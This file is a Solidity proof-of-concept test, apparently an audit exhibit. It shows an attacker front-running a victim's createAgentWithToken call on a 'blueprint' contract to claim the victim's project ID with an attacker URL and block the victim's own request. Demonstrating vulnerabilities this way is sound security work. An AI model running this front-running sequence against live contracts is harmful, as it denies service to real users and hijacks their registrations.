// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L12b1_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xA11CE);
    address constant VICTIM1 = address(0xB0B1);
    address constant VICTIM2 = address(0xB0B2);

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address[3] memory users = [ATTACKER, VICTIM1, VICTIM2];
        for (uint256 i = 0; i < users.length; i++) {
            mockToken.mint(users[i], 1000e18);
            vm.prank(users[i]);
            mockToken.approve(address(blueprint), type(uint256).max);
        }
    }

    function _probeData(bytes32 pid, string memory url) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid, "proposal", address(0), url, address(0)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);
        _setupPayments();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory prop = "proposal";
        string memory url1 = "https://victim1.example";
        string memory url2 = "https://victim2.example";
        string memory urlA = "https://attacker.example";

        // Baseline: a legitimate createAgentWithToken succeeds for a fresh projectId.
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid1, prop, address(0), url1, address(mockToken)
        );
        vm.startPrank(VICTIM1);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "baseline createAgent failed");

        // Attacker front-runs victim2's pending request for pid2 with a different serverURL.
        vm.startPrank(ATTACKER);
        blueprint.createAgentWithToken(pid2, prop, address(0), urlA, address(mockToken));
        vm.stopPrank();

        // Attacker's request is now registered for pid2.
        (,, bytes32[] memory ids) = blueprint.getProjectInfo(pid2);
        assertGt(ids.length, 0, "attacker request not registered");

        // Victim2's fresh legitimate request for pid2 is now blocked.
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid2, prop, address(0), url2, address(mockToken)
        );
        vm.startPrank(VICTIM2);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "victim2 createAgent succeeded despite front-run");
    }
}

